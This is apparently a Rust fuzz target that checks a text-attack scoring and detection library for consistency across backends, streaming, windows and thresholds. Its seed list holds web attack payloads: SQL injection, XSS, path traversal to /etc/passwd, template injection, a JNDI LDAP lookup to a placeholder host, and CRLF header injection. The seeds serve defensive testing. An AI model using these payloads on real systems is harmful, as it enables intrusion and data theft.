//! The `score` target: scoring of arbitrary text.
//!
//! Input: one byte that selects the embedded model (bits 0 and 1) and the
//! number of split points (bits 2 to 4), one byte whose bits turn off the
//! fuzzed threshold of each category, eight fuzzed thresholds, the split
//! points as 16-bit values, and then the text, of at most [`MAX_TEXT`]
//! bytes.
//!
//! Checks, for the text:
//!
//! - `Scorer::score` is equal on every supported backend, and is
//!   `Scores::ZERO` for a text shorter than `MIN_INPUT_LEN`.
//! - A `ScoreStream` fed the text in the fuzzed parts finishes with the
//!   same scores, and its running scores never decrease and never exceed
//!   them. A second input on the same stream scores the same again.
//! - `Scorer::windows` yields `window_count` windows with the ranges of
//!   `window_range`, and their highest scores are the scores.
//! - `Scorer::logits(..).scores()` is the scores.
//! - `Detector::detect` returns the scores, and flags a category exactly
//!   when the preset threshold of that category flags its score. A
//!   `Detection` of fuzzed thresholds agrees the same way.

use std::io::Write as _;
use std::sync::OnceLock;

use string2fingerprint::fingerprint::{MIN_INPUT_LEN, window_count, window_range};
use string2fingerprint::model::{EmbeddedModel, Logits};
use string2fingerprint::{
    Backend, Category, Detection, Detector, Preset, Scorer, Scores, Threshold, Thresholds,
};

use crate::{Input, expect_ok};

/// The longest text scored, which keeps an execution fast.
pub const MAX_TEXT: usize = 64 * 1024;

/// The most split points of the stream.
const MAX_SPLITS: usize = 7;

/// The scorers of one embedded model on every supported backend, the
/// preferred one first, and the detector of its preset.
struct Fixture {
    scorers: Vec<Scorer>,
    detector: Detector,
}

/// Returns the fixture of each preset, in the order of [`Preset::ALL`].
fn fixtures() -> &'static [Fixture] {
    static FIXTURES: OnceLock<Vec<Fixture>> = OnceLock::new();
    FIXTURES.get_or_init(|| {
        for &backend in Backend::PREFERENCE {
            match Scorer::new().with_backend(backend) {
                Ok(scorer) => {
                    assert!(
                        backend.is_supported(),
                        "an unsupported backend was accepted"
                    );
                    assert!(
                        scorer.backend() == backend,
                        "the scorer runs another backend"
                    );
                }
                Err(error) => {
                    assert!(!backend.is_supported(), "a supported backend was refused");
                    assert!(
                        error.backend() == backend,
                        "the error names another backend"
                    );
                }
            }
        }
        Preset::ALL
            .iter()
            .map(|&preset| {
                let model: EmbeddedModel = preset.model();
                let scorers: Vec<Scorer> = Backend::supported()
                    .map(|backend| {
                        expect_ok(
                            Scorer::with_embedded(model).with_backend(backend),
                            "a supported backend is accepted",
                        )
                    })
                    .collect();
                assert!(
                    scorers.last().map(Scorer::backend) == Some(Backend::Scalar),
                    "the scalar backend is supported last"
                );
                Fixture {
                    scorers,
                    detector: Detector::with_preset(preset),
                }
            })
            .collect()
    })
}

/// Returns whether `threshold` flags `score`, from its documented meaning:
/// the threshold `t` flags every score of at least `t`, and `never` none.
fn expected_flag(threshold: Threshold, score: u8) -> bool {
    threshold.score().is_some_and(|lowest| score >= lowest)
}

/// Checks that `detection` holds `scores` and flags what `thresholds` do.
fn check_detection(detection: &Detection, scores: Scores, thresholds: &Thresholds) {
    assert!(
        detection.scores() == scores,
        "a detection changed the scores"
    );
    let mut flagged = 0;
    for category in Category::ALL {
        let expected = expected_flag(thresholds.get(category), scores.get(category));
        assert!(
            detection.contains(category) == expected,
            "the detection disagrees with the threshold of {category}"
        );
        flagged += usize::from(expected);
    }
    assert!(
        detection.flagged().len() == flagged,
        "flagged count differs"
    );
    assert!(
        detection.is_flagged() == (flagged > 0),
        "is_flagged differs"
    );
    assert!(
        detection.flagged() == scores.flagged(thresholds),
        "Scores::flagged differs"
    );
}

/// Asserts that `running` is at most `last` in every category.
fn assert_at_most(running: Scores, last: Scores, what: &str) {
    for category in Category::ALL {
        assert!(
            running.get(category) <= last.get(category),
            "{what} exceeds the final score"
        );
    }
}

/// Runs the harness on the fuzzer's bytes.
pub fn run(data: &[u8]) {
    let mut input = Input::new(data);
    let selector = input.byte();
    let fixture = &fixtures()[usize::from(selector & 3)];
    let splits = usize::from((selector >> 2) & 7).min(MAX_SPLITS);
    let never = input.byte();
    let mut thresholds = [Threshold::ALWAYS; Category::COUNT];
    for (index, threshold) in thresholds.iter_mut().enumerate() {
        let score = input.byte();
        *threshold = if never & (1 << index) == 0 {
            Threshold::at(score)
        } else {
            Threshold::NEVER
        };
    }
    let fuzzed_thresholds = Thresholds::from_array(thresholds);
    let mut cuts = [0usize; MAX_SPLITS];
    for cut in &mut cuts[..splits] {
        *cut = usize::from(input.u16());
    }
    let rest = input.rest();
    let text = &rest[..rest.len().min(MAX_TEXT)];
    for cut in &mut cuts[..splits] {
        *cut %= text.len() + 1;
    }
    cuts[..splits].sort_unstable();

    let (preferred, others) = fixture
        .scorers
        .split_first()
        .expect("a backend is supported");
    let scores = preferred.score(text);
    for scorer in others {
        assert!(
            scorer.score(text) == scores,
            "backend {} differs",
            scorer.backend()
        );
    }
    if text.len() < MIN_INPUT_LEN {
        assert!(scores == Scores::ZERO, "a short input has a score");
    }

    // The stream, fed the fuzzed parts, alternately through `update` and
    // `io::Write`.
    let mut stream = preferred.stream();
    let mut running = Scores::ZERO;
    let mut start = 0;
    for (index, &end) in cuts[..splits].iter().chain([&text.len()]).enumerate() {
        let part = &text[start..end];
        if index % 2 == 0 {
            stream.update(part);
        } else {
            expect_ok(stream.write_all(part), "a stream accepts every write");
        }
        start = end;
        let now = stream.scores();
        assert_at_most(running, now, "an earlier running score");
        assert_at_most(now, scores, "a running score");
        running = now;
        assert!(
            stream.len() == end as u64,
            "the stream counts another length"
        );
    }
    assert!(
        stream.finish() == scores,
        "the stream differs from Scorer::score"
    );
    assert!(stream.is_empty(), "finish does not start a new input");
    assert!(stream.scores() == Scores::ZERO, "finish keeps scores");
    stream.update(text);
    assert!(
        stream.finish() == scores,
        "a second input on the stream differs"
    );

    // The windows.
    let windows = preferred.windows(text);
    let count = window_count(text.len());
    assert!(
        windows.len() == count,
        "the window iterator has another length"
    );
    let mut highest = Scores::ZERO;
    let mut seen = 0;
    for window in windows {
        assert!(window.index() == seen, "a window has another index");
        assert!(
            Some(window.range()) == window_range(text.len(), seen),
            "a window has another range"
        );
        highest = highest.max_with(window.scores());
        seen += 1;
    }
    assert!(seen == count, "the windows are not window_count");
    if count > 0 {
        assert!(window_range(text.len(), 0).map(|range| range.start) == Some(0));
        assert!(window_range(text.len(), count - 1).map(|range| range.end) == Some(text.len()));
    }
    assert!(
        highest == scores,
        "the highest window scores differ from Scorer::score"
    );

    // The logits, on the scalar backend.
    let scalar = fixture.scorers.last().expect("a backend is supported");
    let logits = scalar.logits(text);
    assert!(logits.scores() == scores, "the logits score differently");
    if count == 0 {
        assert!(
            logits == Logits::NONE,
            "an input without a window has logits"
        );
    }

    // The detections.
    let detection = fixture.detector.detect(text);
    check_detection(&detection, scores, &fixture.detector.thresholds());
    check_detection(
        &Detection::new(scores, &fuzzed_thresholds),
        scores,
        &fuzzed_thresholds,
    );
}

/// Returns the seed inputs: attack and benign texts of several lengths,
/// with each model and a few split points.
#[must_use]
pub fn seeds() -> Vec<Vec<u8>> {
    let mut long = b"name=alice&comment=".to_vec();
    long.extend(std::iter::repeat_n(b'a', 700));
    long.extend_from_slice(b"&file=../../../../etc/passwd%00");
    let texts: [&[u8]; 9] = [
        b"",
        b"x",
        b"1' OR '1'='1",
        b"<img src=x onerror=alert(document.domain)>",
        b"/search?q=%2525%252e%252e%252f&x=%u0041",
        b"{{7*7}} ${jndi:ldap://example.invalid/a}",
        b"X-Id: 1\r\nSet-Cookie: session=1",
        b"\xC0\xAF\xFF\xFE\x00\x01;\x1B[31m",
        &long,
    ];
    let mut seeds = Vec::new();
    for (index, text) in texts.iter().enumerate() {
        // Every model, two split points for the even texts, and fuzzed
        // thresholds that flag at 128 except in the last category.
        let model = (index % 4) as u8;
        let splits: u8 = if index % 2 == 0 { 2 } else { 0 };
        let mut seed = vec![model | (splits << 2), 0x80];
        seed.extend([128; Category::COUNT]);
        if splits == 2 {
            seed.extend(3u16.to_le_bytes());
            seed.extend(300u16.to_le_bytes());
        }
        seed.extend_from_slice(text);
        seeds.push(seed);
    }
    seeds
}
